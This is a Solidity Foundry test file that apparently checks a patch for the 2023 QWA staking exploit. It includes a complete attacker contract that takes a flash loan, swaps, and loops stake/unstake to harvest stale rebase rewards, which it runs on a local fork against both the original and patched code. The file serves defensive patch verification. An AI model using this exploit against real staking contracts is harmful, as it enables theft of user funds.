// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Quantum Wealth Network (QWA) staking exploit (Sep 2023).
//
// The fix (patch/fix.diff): QWAStaking.rebase() moves epoch.end to the first epoch boundary
// after block.timestamp instead of adding a single epoch.length. A backlog of stale epochs is
// settled by one rebase, so stake/unstake calls later in the same transaction cannot mint more
// rewards. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/contracts/Staking.sol) compiled with the on-chain contract's exact compiler
// settings, immutables carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-09-QuantumWN_exp --match-path test/QuantumWN_patch.sol -vv

interface IQWAStaking {
    function unstake(address _to, uint256 _amount, bool _rebase) external;
    function stake(address _to, uint256 _amount) external;
    function rebase() external;
    function epoch() external view returns (uint256 length, uint256 number, uint256 end, uint256 distribute);
}

IBalancerVault constant BALANCER = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
IERC20 constant WETH_ = IERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IUniswapV2Router constant ROUTER = IUniswapV2Router(payable(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D));
IERC20 constant QWA_T = IERC20(0xc14F8A4C8272b8466659D0f058895E2F9D3ae065);
IQWAStaking constant STAKING = IQWAStaking(0x69422c7F237D70FCd55C218568a67d00dc4ea068);
IERC20 constant SQWA = IERC20(0xf5bF1f78EDa7537F9cAb002a8F533e2733DDfBbC);

/// The DeFiHackLabs attack from test/QuantumWN_exp.sol, moved into its own contract so it can
/// run against both versions. `loop()` exposes the stake/unstake loop on its own.
contract QWAAttacker {
    /// Same as the PoC's testExploit(): 5 WETH flash loan, 40 stake/unstake round-trips.
    function run() external {
        address[] memory token = new address[](1);
        token[0] = address(WETH_);
        uint256[] memory amount = new uint256[](1);
        amount[0] = 5 ether;
        BALANCER.flashLoan(address(this), token, amount, hex"28");
    }

    function receiveFlashLoan(
        address[] memory, /*tokens*/
        uint256[] memory amounts,
        uint256[] memory feeAmounts,
        bytes memory userData
    ) external {
        WETH_.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(WETH_);
        path[1] = address(QWA_T);
        ROUTER.swapExactTokensForTokens(amounts[0], 0, path, address(this), block.timestamp);
        loop(uint8(userData[0]));

        QWA_T.approve(address(ROUTER), type(uint256).max);
        uint256 amount = QWA_T.balanceOf(address(this));
        path[0] = address(QWA_T);
        path[1] = address(WETH_);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
        WETH_.transfer(address(BALANCER), amounts[0] + feeAmounts[0]);
    }

    /// Buy QWA with all WETH this contract holds (no flash loan).
    function buy() external {
        WETH_.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(WETH_);
        path[1] = address(QWA_T);
        ROUTER.swapExactTokensForTokens(WETH_.balanceOf(address(this)), 0, path, address(this), block.timestamp);
    }

    /// The PoC's stake/unstake loop.
    function loop(uint8 rounds) public {
        QWA_T.approve(address(STAKING), type(uint256).max);
        SQWA.approve(address(STAKING), type(uint256).max);
        for (uint8 i = 0; i < rounds; i++) {
            STAKING.stake(address(this), QWA_T.balanceOf(address(this)));
            STAKING.unstake(address(this), SQWA.balanceOf(address(this)), true);
        }
    }
}

contract QuantumWNPatchTest is Test {
    uint256 constant FORK_BLOCK = 18_070_348;
    string constant PATCHED_RUNTIME = "patch/runtime/0x69422c7f237d70fcd55c218568a67d00dc4ea068.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", FORK_BLOCK);
        vm.label(address(STAKING), "QWAStaking");
        vm.label(address(QWA_T), "QWA");
        vm.label(address(SQWA), "sQWA");
    }

    function _applyPatch() internal {
        vm.etch(address(STAKING), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _epochNumber() internal view returns (uint256 n) {
        (, n,,) = STAKING.epoch();
    }

    /// Buy QWA with 5 WETH of the attacker's own (no flash loan), then run the 40-round loop.
    function _ownFundsLoop() internal returns (uint256 qwaBefore, uint256 qwaAfter, uint256 rebases) {
        QWAAttacker attacker = new QWAAttacker();
        deal(address(WETH_), address(attacker), 5 ether);
        attacker.buy();
        qwaBefore = QWA_T.balanceOf(address(attacker));
        uint256 epochBefore = _epochNumber();
        attacker.loop(40);
        qwaAfter = QWA_T.balanceOf(address(attacker));
        rebases = _epochNumber() - epochBefore;
    }

    /// Control: on the original code the PoC's flash-loan attack nets ~0.578 WETH.
    function test_vulnerable_harvestsRebaseRewards() public {
        QWAAttacker attacker = new QWAAttacker();
        uint256 epochBefore = _epochNumber();
        uint256 stakingBefore = QWA_T.balanceOf(address(STAKING));
        attacker.run();
        uint256 profit = WETH_.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WETH profit", profit, 18);
        emit log_named_uint("vulnerable: rebases in one tx", _epochNumber() - epochBefore);
        emit log_named_decimal_uint("vulnerable: staking QWA before", stakingBefore, 9);
        emit log_named_decimal_uint("vulnerable: staking QWA after", QWA_T.balanceOf(address(STAKING)), 9);
        assertGt(profit, 0.5 ether, "vulnerable staking should pay out the backlog");
        assertGt(_epochNumber() - epochBefore, 1, "many rebases in one tx");
    }

    /// Control: the loop alone grows the attacker's QWA on the original code.
    function test_vulnerable_loopHarvestsBacklog() public {
        (uint256 before_, uint256 after_, uint256 rebases) = _ownFundsLoop();
        emit log_named_decimal_uint("vulnerable: QWA before loop", before_, 9);
        emit log_named_decimal_uint("vulnerable: QWA after loop", after_, 9);
        emit log_named_uint("vulnerable: rebases during loop", rebases);
        assertGt(after_, before_ + 1000e9, "loop harvests >1,000 QWA of rewards");
    }

    /// The patched contract: the same flash-loan attack reverts (it cannot repay the loan) and
    /// nothing changes.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        QWAAttacker attacker = new QWAAttacker();
        uint256 epochBefore = _epochNumber();
        uint256 stakingBefore = QWA_T.balanceOf(address(STAKING));
        uint256 vaultBefore = WETH_.balanceOf(address(BALANCER));

        vm.expectRevert(bytes(""));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker WETH", WETH_.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: staking QWA", QWA_T.balanceOf(address(STAKING)), 9);
        assertEq(WETH_.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(QWA_T.balanceOf(address(STAKING)), stakingBefore, "staking keeps its QWA");
        assertEq(_epochNumber(), epochBefore, "no rebase committed");
        assertEq(WETH_.balanceOf(address(BALANCER)), vaultBefore, "vault untouched");
    }

    /// The same loop with the attacker's own capital: on the patched code only one rebase runs
    /// (before the attacker holds sQWA), and 40 round-trips return exactly the QWA put in.
    function test_patched_loopHarvestsNothing() public {
        _applyPatch();
        (uint256 before_, uint256 after_, uint256 rebases) = _ownFundsLoop();
        emit log_named_decimal_uint("patched: QWA before loop", before_, 9);
        emit log_named_decimal_uint("patched: QWA after loop", after_, 9);
        emit log_named_uint("patched: rebases during loop", rebases);
        assertEq(rebases, 1, "the backlog is settled by one rebase");
        assertLe(after_, before_, "no reward harvested");
    }

    /// Staking still works: an overdue rebase catches up in one call, a second call in the same
    /// block is a no-op, and a staker who holds through a real epoch earns that epoch's reward.
    function test_patched_stakeRebaseUnstakeStillWork() public {
        _applyPatch();
        (uint256 length, uint256 number0, uint256 end0,) = STAKING.epoch();
        assertLe(end0, block.timestamp, "fork block has a stale epoch");
        emit log_named_uint("epochs overdue at fork block", (block.timestamp - end0) / length + 1);

        address alice = makeAddr("alice");
        uint256 stakeAmt = 1_000e9;
        deal(address(QWA_T), alice, stakeAmt);
        vm.startPrank(alice);
        QWA_T.approve(address(STAKING), type(uint256).max);
        SQWA.approve(address(STAKING), type(uint256).max);
        STAKING.stake(alice, stakeAmt);
        vm.stopPrank();

        (, uint256 number1, uint256 end1,) = STAKING.epoch();
        assertEq(number1, number0 + 1, "one rebase");
        assertGt(end1, block.timestamp, "epoch.end moved past now");
        assertLe(end1 - block.timestamp, length, "to the next boundary");
        assertEq((end1 - end0) % length, 0, "epoch schedule kept");
        assertEq(SQWA.balanceOf(alice), stakeAmt, "1:1 sQWA");

        STAKING.rebase(); // same block: nothing to do
        assertEq(_epochNumber(), number1, "second rebase is a no-op");

        vm.warp(end1); // one real epoch later
        STAKING.rebase(); // due now: pays the epoch to sQWA holders
        uint256 sBal = SQWA.balanceOf(alice);
        emit log_named_decimal_uint("alice sQWA after one epoch", sBal, 9);
        vm.prank(alice);
        STAKING.unstake(alice, sBal, true);
        uint256 got = QWA_T.balanceOf(alice);
        emit log_named_decimal_uint("alice staked QWA", stakeAmt, 9);
        emit log_named_decimal_uint("alice QWA after one epoch", got, 9);
        assertEq(_epochNumber(), number1 + 1, "next rebase fires when due");
        assertGt(got, stakeAmt, "staker earns the epoch reward");
    }
}
